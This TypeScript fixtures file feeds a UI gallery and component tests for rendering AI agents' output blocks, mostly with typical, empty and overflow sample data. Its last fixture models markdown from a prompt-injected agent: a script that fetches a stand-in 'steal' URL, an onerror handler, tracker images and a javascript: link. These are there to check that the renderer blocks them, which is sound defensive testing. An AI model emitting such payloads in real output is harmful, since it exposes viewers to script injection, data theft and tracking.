import type { AnyBlock, Block } from "@/blocks/blocks";

/** Typed Block data: the gallery draws it, and the component tests reuse it. */
export interface BlockFixture<B extends AnyBlock = Block> {
  /** The state the gallery names it by. */
  state: "typical" | "empty" | "overflow";
  block: B;
}

const longWord = "unbroken".repeat(24);

const longMarkdown = [
  "# A very long note",
  ...Array.from(
    { length: 30 },
    (_, index) =>
      `Paragraph ${String(index + 1)}: the Agent kept reading until the page was long enough to need scrolling, and then it kept going so the card has to cope with every line of it.`,
  ),
  longWord,
  "```\n" + `${longWord}${longWord}` + "\n```",
].join("\n\n");

export const markdownFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "md-typical",
      type: "markdown",
      text: [
        "## Weekly summary",
        "**Two Agents** read 14 pages and wrote 3 notes. See the [changelog](https://example.com/changelog) for the rest.",
        "- Found two broken links\n- ~~Skipped~~ Read the long report\n- [x] Filed the summary",
        "| Page | Words |\n| --- | --- |\n| Intro | 420 |\n| Method | 1310 |",
        "> Nothing needs you this week.",
      ].join("\n\n"),
    },
  },
  { state: "empty", block: { id: "md-empty", type: "markdown", text: "" } },
  {
    state: "overflow",
    block: { id: "md-overflow", type: "markdown", text: longMarkdown },
  },
];

export const keyValueFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "kv-typical",
      type: "key_value",
      items: [
        { key: "Team", value: "hello" },
        { key: "Agent", value: "Researcher" },
        { key: "Cost", value: "$0.04" },
        { key: "Outcome", value: "Finished" },
      ],
    },
  },
  {
    state: "empty",
    block: { id: "kv-empty", type: "key_value", items: [] },
  },
  {
    state: "overflow",
    block: {
      id: "kv-overflow",
      type: "key_value",
      items: [
        { key: `A key with ${longWord}`, value: longWord },
        ...Array.from({ length: 30 }, (_, index) => ({
          key: `Fact ${String(index + 1)}`,
          value: `A value long enough to wrap onto a second line on a phone, number ${String(index + 1)}.`,
        })),
      ],
    },
  },
];

export const linkFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "link-typical",
      type: "link",
      label: "Read the changelog",
      url: "https://example.com/changelog",
    },
  },
  {
    state: "empty",
    block: {
      id: "link-empty",
      type: "link",
      label: "",
      url: "https://example.com",
    },
  },
  {
    state: "overflow",
    block: {
      id: "link-overflow",
      type: "link",
      label: `A label that goes on and on ${longWord} ${longWord}`,
      url: `https://${"deeply.nested.".repeat(8)}example.com/${longWord}?q=${longWord}`,
    },
  },
];

export const tableFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "table-typical",
      type: "table",
      caption: "Words per page",
      columns: ["Page", "Words", "Status"],
      rows: [
        ["Intro", "420", "Done"],
        ["Method", "1,310", "Done"],
        ["Results", "2,050", "In review"],
      ],
    },
  },
  {
    state: "empty",
    block: {
      id: "table-empty",
      type: "table",
      caption: null,
      columns: ["Page", "Words"],
      rows: [],
    },
  },
  {
    // A long table (40 rows) that is also wide (12 columns): it scrolls both ways.
    state: "overflow",
    block: {
      id: "table-overflow",
      type: "table",
      caption: "Forty rows, twelve columns",
      columns: Array.from(
        { length: 12 },
        (_, column) => `Column ${String(column + 1)}`,
      ),
      rows: Array.from({ length: 40 }, (_, row) =>
        Array.from({ length: 12 }, (_, column) =>
          column === 0
            ? `Row ${String(row + 1)}`
            : column === 11
              ? longWord
              : String((row + 1) * (column + 1) * 17),
        ),
      ),
    },
  },
];

const typicalPatch = [
  "diff --git a/notes/plan.md b/notes/plan.md",
  "--- a/notes/plan.md",
  "+++ b/notes/plan.md",
  "@@ -1,5 +1,5 @@",
  " # Plan",
  " ",
  "-Read the old report.",
  "+Read the new report, then file the summary.",
  " ",
  " Done when the summary is filed.",
].join("\n");

const longPatch = [
  "@@ -1,250 +1,250 @@",
  ...Array.from({ length: 250 }, (_, index) => {
    const n = String(index + 1);
    return index % 5 === 2
      ? `-    old_value_${n} = compute(${n})  # ${longWord}`
      : index % 5 === 3
        ? `+    new_value_${n} = compute(${n})  # ${longWord}`
        : `     unchanged_${n}()`;
  }),
].join("\n");

export const diffFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "diff-typical",
      type: "diff",
      path: "notes/plan.md",
      patch: typicalPatch,
    },
  },
  {
    state: "empty",
    block: { id: "diff-empty", type: "diff", path: "notes/plan.md", patch: "" },
  },
  {
    // 500 lines: the 250 above, each a change or a line of context.
    state: "overflow",
    block: {
      id: "diff-overflow",
      type: "diff",
      path: `src/${"deeply/nested/".repeat(6)}${longWord}.py`,
      patch: [
        longPatch,
        longPatch.replace("@@ -1,250 +1,250 @@", "@@ -251,250 +251,250 @@"),
      ].join("\n"),
    },
  },
];

/** A 640 x 360 grey picture, inline so the gallery needs no file. */
const pictureData =
  "data:image/svg+xml," +
  encodeURIComponent(
    "<svg xmlns='http://www.w3.org/2000/svg' width='640' height='360'><rect width='640' height='360' fill='gray'/><text x='320' y='190' font-size='32' text-anchor='middle' fill='white'>Picture</text></svg>",
  );

/** One transparent pixel: an image Block with nothing to show. */
const blankData =
  "data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==";

export const imageFixtures: readonly BlockFixture[] = [
  {
    state: "typical",
    block: {
      id: "image-typical",
      type: "image",
      src: pictureData,
      alt: "A grey picture with the word Picture on it",
      width: 640,
      height: 360,
    },
  },
  {
    state: "empty",
    block: {
      id: "image-empty",
      type: "image",
      src: blankData,
      alt: "",
      width: null,
      height: null,
    },
  },
  {
    state: "overflow",
    block: {
      id: "image-overflow",
      type: "image",
      src: pictureData.replace("width='640'", "width='4000'"),
      alt: `A very wide picture ${longWord}`,
      width: 4000,
      height: 360,
    },
  },
];

/** An image that can't load: the bytes are not a picture. */
export const brokenImage: Block = {
  id: "image-broken",
  type: "image",
  src: "data:image/png;base64,AAAA",
  alt: "A chart of this week's cost",
  width: 640,
  height: 360,
};

export type ButtonsBlockData = Extract<Block, { type: "buttons" }>;

const typicalButtons: ButtonsBlockData = {
  id: "buttons-typical",
  type: "buttons",
  buttons: [
    { label: "Approve", action: "approve", style: "primary" },
    { label: "Ask for changes", action: "changes", style: "secondary" },
  ],
};

export const buttonsFixtures: readonly BlockFixture[] = [
  { state: "typical", block: typicalButtons },
  {
    state: "empty",
    block: { id: "buttons-empty", type: "buttons", buttons: [] },
  },
  {
    state: "overflow",
    block: {
      id: "buttons-overflow",
      type: "buttons",
      buttons: [
        {
          label: `A label that is far too long ${longWord}`,
          action: "long",
          style: "primary",
        },
        ...Array.from<unknown, ButtonsBlockData["buttons"][number]>(
          { length: 11 },
          (_, index) => ({
            label: `Option number ${String(index + 1)}`,
            action: `option-${String(index + 1)}`,
            style: index === 10 ? "destructive" : "secondary",
          }),
        ),
      ],
    },
  },
];

/** The same buttons with a destructive one, for the disabled and pending states. */
export const buttonsWithDestructive: ButtonsBlockData = {
  id: "buttons-states",
  type: "buttons",
  buttons: [
    { label: "Approve", action: "approve", style: "primary" },
    { label: "Ask for changes", action: "changes", style: "secondary" },
    { label: "Reject", action: "reject", style: "destructive" },
  ],
};

/** A Block of a kind a newer server sends and this app has never heard of. */
export const unknownBlock: AnyBlock = { id: "unknown-1", type: "sparkline" };

/** Where the hostile fixture's outside requests would go. A request there is a failure. */
export const hostileHost = "evil.example.test";

/**
 * Markdown as a prompt-injected Agent would write it: a script, an outside image three
 * ways, and a `javascript:` link. Nothing runs, nothing is fetched, and the link shows as
 * plain text.
 */
export const hostileBlock: Block = {
  id: "md-hostile",
  type: "markdown",
  text: [
    "A normal paragraph before the trouble.",
    `<script>document.title = "hacked"; fetch("https://${hostileHost}/steal")</script>`,
    `<img src="https://${hostileHost}/pixel.png" alt="pixel" onerror="document.title = 'hacked'">`,
    `![tracker](https://${hostileHost}/tracker.png)`,
    "[Click for a prize](javascript:document.title='hacked')",
    `[A real link](https://${hostileHost}/page)`,
  ].join("\n\n"),
};
